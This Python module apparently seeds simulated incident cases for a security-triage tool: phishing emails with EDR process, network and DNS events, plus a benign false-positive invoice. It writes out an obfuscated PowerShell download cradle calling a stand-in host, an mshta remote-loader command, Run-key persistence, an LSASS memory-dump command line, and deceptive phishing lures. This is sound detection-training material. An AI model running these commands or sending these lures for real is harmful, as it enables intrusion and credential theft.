from __future__ import annotations

import base64
from typing import Any


def _ps_utf16le_b64(script: str) -> str:
    return base64.b64encode(script.encode("utf-16le")).decode("ascii")


STAGE1_PS = (
    "I`E`X (New-Object Net.WebClient).D`o`w`n`l`o`a`dString('https://cdn-telemetry-edge.net/stage2.ps1'); "
    "Invoke-WebRequest -Uri 'https://198.51.100.42/checkin'"
)

MACRO_SPEARPHISH_EML = """Return-Path: <bounce@acrne-corp.com>
Received: from mail-out-42.bulletproof-vps.nl (mail-out-42.bulletproof-vps.nl [198.51.100.42])
    by mx-ingress-01.acme.io with ESMTPS id k91a82;
    Tue, 16 Dec 2026 14:02:11 +0000
Received: from localhost (workstation [10.99.0.4])
    by mail-out-42.bulletproof-vps.nl with ESMTP id a12b09;
    Tue, 16 Dec 2026 14:02:04 +0000
Authentication-Results: mx-ingress-01.acme.io;
    spf=fail (sender IP 198.51.100.42 not authorized for acrne-corp.com);
    dkim=fail (signature verification failed);
    dmarc=fail (p=quarantine dis=none) header.from=acrne-corp.com
From: "ACME Payroll & Compensation" <payroll-desk@acrne-corp.com>
Reply-To: "Payroll Verification" <collect@payroll-update-portal.net>
To: elena.vance@acme.io
Subject: ACTION REQUIRED: Sign Q4 Executive Bonus Adjustment Schedule
Date: Tue, 16 Dec 2026 14:02:04 +0000
Message-ID: <20261216140204.99120@acrne-corp.com>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="cb-boundary-401"

--cb-boundary-401
Content-Type: text/html; charset="utf-8"

<html><body>
<p>Hi Elena,</p>
<p>Please open the attached macro-enabled worksheet and enable editing to confirm your Q4 bonus payout before 17:00 UTC, or verify directly at
<a href="https://cdn-telemetry-edge.net/payroll-sso">https://payroll.acme-corp.com/q4-review</a>.</p>
</body></html>

--cb-boundary-401
Content-Type: application/vnd.ms-word.document.macroEnabled.12; name="Q4_Bonus_Schedule.docm"
Content-Disposition: attachment; filename="Q4_Bonus_Schedule.docm"
Content-Transfer-Encoding: base64

UEsDBBQAAAAIAFhaaz0AAAAAAAAAAAAAAAAJAAAAVmJhUHJvamVjdC5iaW5BdXRvT3Blbl9TaGVsbF9NYWNyb19QYXlsb2FkXzIwMjY=
--cb-boundary-401--
"""

AITM_OAUTH_EML = """Return-Path: <mailer@okta-verify-login.com>
Received: from proxy-fra1.okta-auth-proxy.net (proxy-fra1.okta-auth-proxy.net [203.0.113.88])
    by mx-ingress-02.acme.io with ESMTPS id m72f19;
    Tue, 16 Dec 2026 15:10:02 +0000
Authentication-Results: mx-ingress-02.acme.io;
    spf=fail; dkim=none; dmarc=fail header.from=okta-verify-login.com
From: "Okta Workforce Identity Alert" <security-noreply@okta-verify-login.com>
To: devon.park@acme.io
Subject: Urgent: Unrecognized FIDO2 Device Added to Your ACME Okta Account
Date: Tue, 16 Dec 2026 15:10:00 +0000
Message-ID: <aitm-402@okta-verify-login.com>
MIME-Version: 1.0
Content-Type: text/html; charset="utf-8"

<html><body>
<p>An unrecognized passkey was registered to <b>devon.park@acme.io</b> from Frankfurt, DE.</p>
<p>If this was not you, revoke the device immediately:
<a href="https://login.okta-auth-proxy.net/oauth2/v1/authorize?client_id=acme-prod">https://acme.okta.com/enduser/settings</a></p>
</body></html>
"""

LNK_TUNNEL_EML = """Return-Path: <dispatch@logistics-freight-notice.com>
Received: from relay9.fileshare-cdn.org (relay9.fileshare-cdn.org [198.51.100.211])
    by mx-ingress-01.acme.io with ESMTPS id z18c44;
    Tue, 16 Dec 2026 16:00:12 +0000
Authentication-Results: mx-ingress-01.acme.io;
    spf=fail; dkim=fail; dmarc=fail header.from=logistics-freight-notice.com
From: "DHL Customs Hold" <dispatch@logistics-freight-notice.com>
To: marcus.hill@acme.io
Subject: Customs Clearance Hold — Waybill #884120
Date: Tue, 16 Dec 2026 16:00:09 +0000
Message-ID: <lnk-403@logistics-freight-notice.com>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="cb-boundary-403"

--cb-boundary-403
Content-Type: text/plain; charset="utf-8"

Attached is your commercial customs waybill PDF. Open on your Windows workstation to sign release.

--cb-boundary-403
Content-Type: application/octet-stream; name="Waybill_884120.pdf.lnk"
Content-Disposition: attachment; filename="Waybill_884120.pdf.lnk"
Content-Transfer-Encoding: base64

TAAAABQCFDAAAgAAAE1TSFRBLkVYRSBodHRwczovL2Ryb3AuZmlsZXNoYXJlLWNkbi5vcmcvbG9hZGVyLmh0YQ==
--cb-boundary-403--
"""

BENIGN_VENDOR_EML = """Return-Path: <bounces+91827@em481.sendgrid.net>
Received: from o1.ptr4192.sendgrid.net (o1.ptr4192.sendgrid.net [167.89.101.45])
    by mx-ingress-01.acme.io with ESMTPS id b04d11;
    Tue, 16 Dec 2026 13:15:00 +0000
Authentication-Results: mx-ingress-01.acme.io;
    spf=softfail (transitioning sender sendgrid.net);
    dkim=pass header.d=cloudmetrics.io;
    dmarc=pass header.from=cloudmetrics.io
From: "CloudMetrics Accounts Receivable" <billing@cloudmetrics.io>
To: ap-invoices@acme.io
Subject: CloudMetrics December 2026 SaaS Usage Invoice (#INV-2026-1209)
Date: Tue, 16 Dec 2026 13:14:58 +0000
Message-ID: <inv-1209@cloudmetrics.io>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="cb-boundary-404"

--cb-boundary-404
Content-Type: text/html; charset="utf-8"

<html><body>
<p>Hello ACME Accounts Payable,</p>
<p>Your December invoice is attached as a standard PDF and available in the customer portal at
<a href="https://billing.cloudmetrics.io/invoices/2026-1209">https://billing.cloudmetrics.io/invoices/2026-1209</a>.</p>
</body></html>

--cb-boundary-404
Content-Type: application/pdf; name="CloudMetrics_INV_2026_1209.pdf"
Content-Disposition: attachment; filename="CloudMetrics_INV_2026_1209.pdf"
Content-Transfer-Encoding: base64

JVBERi0xLjQKMSAwIG9iago8PCAvVHlwZSAvQ2F0YWxvZyA+PgplbmRvYmoK
--cb-boundary-404--
"""


def get_seeded_cases() -> list[dict[str, Any]]:
    encoded_ps = _ps_utf16le_b64(STAGE1_PS)
    return [
        {
            "slug": "macro_spearphish_c2",
            "case_number": "CASE-2026-401",
            "title": "Payroll .docm Spearphish → Encoded PowerShell → 60s HTTPS C2 Beacon",
            "summary": (
                "Homoglyph domain 'acrne-corp.com' bypassed user visual inspection with a macro-enabled "
                "Q4_Bonus_Schedule.docm attachment. WINWORD.EXE spawned caret-obfuscated cmd.exe and UTF-16LE "
                "Base64 PowerShell download cradle, registered a 30-minute Scheduled Task, and initiated "
                "low-jitter 60s HTTPS beaconing via rundll32.exe to 198.51.100.42:443."
            ),
            "severity": "critical",
            "host_name": "WKSTN-FIN-042",
            "host_ip": "10.24.18.42",
            "affected_user": "ACME\\elena.vance",
            "opened_at": "2026-12-16T14:06:00Z",
            "is_active": True,
            "raw_eml": MACRO_SPEARPHISH_EML,
            "edr_events": [
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T14:03:10Z",
                    "process_guid": "{401-guid-outlook}",
                    "parent_process_guid": None,
                    "pid": 4120,
                    "ppid": 1840,
                    "image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
                    "command_line": "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"",
                    "user": "ACME\\elena.vance",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T14:03:42Z",
                    "process_guid": "{401-guid-winword}",
                    "parent_process_guid": "{401-guid-outlook}",
                    "pid": 6892,
                    "ppid": 4120,
                    "image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                    "command_line": "\"WINWORD.EXE\" /n \"C:\\Users\\elena.vance\\Downloads\\Q4_Bonus_Schedule.docm\"",
                    "user": "ACME\\elena.vance",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T14:03:55Z",
                    "process_guid": "{401-guid-cmd}",
                    "parent_process_guid": "{401-guid-winword}",
                    "pid": 7104,
                    "ppid": 6892,
                    "image": "C:\\Windows\\System32\\cmd.exe",
                    "command_line": f"c^m^d.exe /c p^o^w^e^r^s^h^e^l^l.exe -nop -w hidden -enc {encoded_ps}",
                    "user": "ACME\\elena.vance",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T14:03:56Z",
                    "process_guid": "{401-guid-ps}",
                    "parent_process_guid": "{401-guid-cmd}",
                    "pid": 7310,
                    "ppid": 7104,
                    "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "command_line": f"powershell.exe -nop -w hidden -EncodedCommand {encoded_ps}",
                    "user": "ACME\\elena.vance",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 22,
                    "timestamp": "2026-12-16T14:03:57Z",
                    "process_guid": "{401-guid-ps}",
                    "image": "powershell.exe",
                    "query_name": "cdn-telemetry-edge.net",
                    "query_results": "198.51.100.42",
                },
                {
                    "event_id": 11,
                    "timestamp": "2026-12-16T14:04:02Z",
                    "process_guid": "{401-guid-ps}",
                    "image": "powershell.exe",
                    "target_filename": "C:\\Users\\Public\\sync.dll",
                    "sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T14:04:05Z",
                    "process_guid": "{401-guid-schtasks}",
                    "parent_process_guid": "{401-guid-ps}",
                    "pid": 7540,
                    "ppid": 7310,
                    "image": "C:\\Windows\\System32\\schtasks.exe",
                    "command_line": "schtasks.exe /create /sc minute /mo 30 /tn \"AcmeTelemetrySync\" /tr \"rundll32.exe C:\\Users\\Public\\sync.dll,Run\"",
                    "user": "ACME\\elena.vance",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T14:04:08Z",
                    "process_guid": "{401-guid-rundll}",
                    "parent_process_guid": "{401-guid-ps}",
                    "pid": 7688,
                    "ppid": 7310,
                    "image": "C:\\Windows\\System32\\rundll32.exe",
                    "command_line": "rundll32.exe C:\\Users\\Public\\sync.dll,Run",
                    "user": "ACME\\elena.vance",
                    "integrity_level": "Medium",
                },
                # 5 periodic HTTPS C2 callbacks (~60s apart -> low jitter CV)
                {
                    "event_id": 3,
                    "timestamp": "2026-12-16T14:04:10Z",
                    "process_guid": "{401-guid-rundll}",
                    "image": "rundll32.exe",
                    "dest_ip": "198.51.100.42",
                    "dest_port": 443,
                    "protocol": "tcp",
                    "bytes_out": 1840,
                },
                {
                    "event_id": 3,
                    "timestamp": "2026-12-16T14:05:08Z",
                    "process_guid": "{401-guid-rundll}",
                    "image": "rundll32.exe",
                    "dest_ip": "198.51.100.42",
                    "dest_port": 443,
                    "protocol": "tcp",
                    "bytes_out": 1910,
                },
                {
                    "event_id": 3,
                    "timestamp": "2026-12-16T14:06:11Z",
                    "process_guid": "{401-guid-rundll}",
                    "image": "rundll32.exe",
                    "dest_ip": "198.51.100.42",
                    "dest_port": 443,
                    "protocol": "tcp",
                    "bytes_out": 1795,
                },
                {
                    "event_id": 3,
                    "timestamp": "2026-12-16T14:07:09Z",
                    "process_guid": "{401-guid-rundll}",
                    "image": "rundll32.exe",
                    "dest_ip": "198.51.100.42",
                    "dest_port": 443,
                    "protocol": "tcp",
                    "bytes_out": 2120,
                },
                {
                    "event_id": 3,
                    "timestamp": "2026-12-16T14:08:10Z",
                    "process_guid": "{401-guid-rundll}",
                    "image": "rundll32.exe",
                    "dest_ip": "198.51.100.42",
                    "dest_port": 443,
                    "protocol": "tcp",
                    "bytes_out": 1860,
                },
            ],
            "seed_evidence": [
                {
                    "artifact_type": "email_header",
                    "label": "Homoglyph From Domain & DMARC Fail (acrne-corp.com)",
                    "content_excerpt": "From: payroll-desk@acrne-corp.com | dmarc=fail | spf=fail (198.51.100.42)",
                    "note": "Initial access vector spoofing acme-corp.com via 'rn'->'m' substitution",
                },
                {
                    "artifact_type": "decoded_payload",
                    "label": "Decoded UTF-16LE PowerShell Stager (PID 7310)",
                    "content_excerpt": STAGE1_PS,
                    "note": "De-obfuscated from WINWORD -> cmd.exe -> powershell -EncodedCommand",
                },
            ],
        },
        {
            "slug": "aitm_oauth_harvest",
            "case_number": "CASE-2026-402",
            "title": "Evilginx AitM Okta OAuth Reverse-Proxy Credential & Session Harvest",
            "summary": (
                "Spearphish impersonating Okta Workforce Identity used a deceptive HTML anchor displaying "
                "'https://acme.okta.com/enduser/settings' while routing msedge.exe to an Evilginx2 AitM "
                "proxy at 'login.okta-auth-proxy.net' (203.0.113.88). Zero host malware dropped — requires "
                "IdP session/token revocation and domain block rather than endpoint re-image."
            ),
            "severity": "high",
            "host_name": "WKSTN-ENG-119",
            "host_ip": "10.24.32.119",
            "affected_user": "ACME\\devon.park",
            "opened_at": "2026-12-16T15:14:00Z",
            "is_active": False,
            "raw_eml": AITM_OAUTH_EML,
            "edr_events": [
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T15:11:04Z",
                    "process_guid": "{402-guid-outlook}",
                    "parent_process_guid": None,
                    "pid": 3210,
                    "ppid": 1400,
                    "image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
                    "command_line": "\"OUTLOOK.EXE\"",
                    "user": "ACME\\devon.park",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T15:11:19Z",
                    "process_guid": "{402-guid-edge}",
                    "parent_process_guid": "{402-guid-outlook}",
                    "pid": 8840,
                    "ppid": 3210,
                    "image": "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
                    "command_line": "\"msedge.exe\" \"https://login.okta-auth-proxy.net/oauth2/v1/authorize?client_id=acme-prod\"",
                    "user": "ACME\\devon.park",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 22,
                    "timestamp": "2026-12-16T15:11:20Z",
                    "process_guid": "{402-guid-edge}",
                    "image": "msedge.exe",
                    "query_name": "login.okta-auth-proxy.net",
                    "query_results": "203.0.113.88",
                },
                {
                    "event_id": 3,
                    "timestamp": "2026-12-16T15:11:21Z",
                    "process_guid": "{402-guid-edge}",
                    "image": "msedge.exe",
                    "dest_ip": "203.0.113.88",
                    "dest_port": 443,
                    "protocol": "tcp",
                    "bytes_out": 4320,
                },
            ],
            "seed_evidence": [
                {
                    "artifact_type": "email_header",
                    "label": "Deceptive HTML Anchor Mismatch (acme.okta.com -> login.okta-auth-proxy.net)",
                    "content_excerpt": "<a href='https://login.okta-auth-proxy.net/oauth2/v1/authorize'>https://acme.okta.com/enduser/settings</a>",
                    "note": "Confirmed AitM reverse-proxy phishing lure clicked in msedge.exe",
                }
            ],
        },
        {
            "slug": "lnk_dns_tunnel_exfil",
            "case_number": "CASE-2026-403",
            "title": "Double-Extension .pdf.lnk → mshta.exe + LSASS MiniDump + High-Entropy DNS Tunnel",
            "summary": (
                "Customs lure delivered 'Waybill_884120.pdf.lnk' which invoked mshta.exe to pull a remote "
                "HTA loader, dumped LSASS process memory via comsvcs.dll MiniDump, and exfiltrated chunks "
                "over high-entropy (>4.3 bits/char) DNS TXT/A queries to exfil-dns-gate.org."
            ),
            "severity": "critical",
            "host_name": "WKSTN-OPS-017",
            "host_ip": "10.24.44.17",
            "affected_user": "ACME\\marcus.hill",
            "opened_at": "2026-12-16T16:05:00Z",
            "is_active": False,
            "raw_eml": LNK_TUNNEL_EML,
            "edr_events": [
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T16:01:10Z",
                    "process_guid": "{403-guid-explorer}",
                    "parent_process_guid": None,
                    "pid": 2410,
                    "ppid": 980,
                    "image": "C:\\Windows\\explorer.exe",
                    "command_line": "C:\\Windows\\explorer.exe",
                    "user": "ACME\\marcus.hill",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T16:01:35Z",
                    "process_guid": "{403-guid-mshta}",
                    "parent_process_guid": "{403-guid-explorer}",
                    "pid": 9104,
                    "ppid": 2410,
                    "image": "C:\\Windows\\System32\\mshta.exe",
                    "command_line": "mshta.exe https://drop.fileshare-cdn.org/loader.hta",
                    "user": "ACME\\marcus.hill",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 3,
                    "timestamp": "2026-12-16T16:01:36Z",
                    "process_guid": "{403-guid-mshta}",
                    "image": "mshta.exe",
                    "dest_ip": "198.51.100.211",
                    "dest_port": 443,
                    "protocol": "tcp",
                    "bytes_out": 1290,
                },
                {
                    "event_id": 13,
                    "timestamp": "2026-12-16T16:01:40Z",
                    "process_guid": "{403-guid-mshta}",
                    "image": "mshta.exe",
                    "target_object": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\ OpsUpdater",
                    "details": "mshta.exe https://drop.fileshare-cdn.org/loader.hta",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T16:01:44Z",
                    "process_guid": "{403-guid-dump}",
                    "parent_process_guid": "{403-guid-mshta}",
                    "pid": 9320,
                    "ppid": 9104,
                    "image": "C:\\Windows\\System32\\rundll32.exe",
                    "command_line": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 644 C:\\Temp\\lsass.dmp full",
                    "user": "ACME\\marcus.hill",
                    "integrity_level": "High",
                },
                {
                    "event_id": 10,
                    "timestamp": "2026-12-16T16:01:45Z",
                    "process_guid": "{403-guid-dump}",
                    "image": "rundll32.exe",
                    "target_image": "C:\\Windows\\System32\\lsass.exe",
                    "granted_access": "0x1fffff",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T16:01:52Z",
                    "process_guid": "{403-guid-dnsexfil}",
                    "parent_process_guid": "{403-guid-mshta}",
                    "pid": 9488,
                    "ppid": 9104,
                    "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "command_line": "powershell.exe -nop -c \"Resolve-DnsName *.exfil-dns-gate.org\"",
                    "user": "ACME\\marcus.hill",
                    "integrity_level": "Medium",
                },
                {
                    "event_id": 22,
                    "timestamp": "2026-12-16T16:01:54Z",
                    "process_guid": "{403-guid-dnsexfil}",
                    "image": "powershell.exe",
                    "query_name": "a9f4c82e71b03d5e9k2m7x4q8z1w5v3r.exfil-dns-gate.org",
                    "query_results": "198.51.100.211",
                },
                {
                    "event_id": 22,
                    "timestamp": "2026-12-16T16:01:56Z",
                    "process_guid": "{403-guid-dnsexfil}",
                    "image": "powershell.exe",
                    "query_name": "p8x1v6n3m9q4w7e2r5t0y8u3i6o1a4s7.exfil-dns-gate.org",
                    "query_results": "198.51.100.211",
                },
                {
                    "event_id": 22,
                    "timestamp": "2026-12-16T16:01:58Z",
                    "process_guid": "{403-guid-dnsexfil}",
                    "image": "powershell.exe",
                    "query_name": "k3j7h2g9f5d1s8a4z6x0c3v9b2n7m1q5.exfil-dns-gate.org",
                    "query_results": "198.51.100.211",
                },
            ],
            "seed_evidence": [
                {
                    "artifact_type": "process_command",
                    "label": "LSASS Memory Dump via comsvcs.dll MiniDump (PID 9320)",
                    "content_excerpt": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 644 C:\\Temp\\lsass.dmp full",
                    "note": "Credential Access T1003.001 prior to DNS tunnel exfiltration",
                }
            ],
        },
        {
            "slug": "benign_vendor_invoice",
            "case_number": "CASE-2026-404",
            "title": "SendGrid SaaS Vendor PDF Invoice & Signed IT Health Script [Benign FP]",
            "summary": (
                "User-reported billing email from CloudMetrics arrived via Twilio SendGrid with SPF softfail "
                "but valid DKIM and DMARC alignment (dmarc=pass) and a clean PDF invoice. Concurrent endpoint "
                "PowerShell execution was an unobfuscated, signed AcmeIT HealthCheck.ps1 script — zero "
                "malicious detections; ideal candidate for scoped false-positive tuning."
            ),
            "severity": "low",
            "host_name": "WKSTN-AP-008",
            "host_ip": "10.24.12.8",
            "affected_user": "ACME\\hannah.cole",
            "opened_at": "2026-12-16T13:20:00Z",
            "is_active": False,
            "raw_eml": BENIGN_VENDOR_EML,
            "edr_events": [
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T13:16:00Z",
                    "process_guid": "{404-guid-svc}",
                    "parent_process_guid": None,
                    "pid": 1120,
                    "ppid": 620,
                    "image": "C:\\Program Files\\AcmeIT\\AgentService.exe",
                    "command_line": "\"C:\\Program Files\\AcmeIT\\AgentService.exe\" --service",
                    "user": "NT AUTHORITY\\SYSTEM",
                    "integrity_level": "System",
                },
                {
                    "event_id": 1,
                    "timestamp": "2026-12-16T13:16:02Z",
                    "process_guid": "{404-guid-ps}",
                    "parent_process_guid": "{404-guid-svc}",
                    "pid": 5412,
                    "ppid": 1120,
                    "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "command_line": "powershell.exe -File \"C:\\Program Files\\AcmeIT\\HealthCheck.ps1\"",
                    "user": "NT AUTHORITY\\SYSTEM",
                    "integrity_level": "System",
                },
            ],
            "seed_evidence": [],
        },
    ]
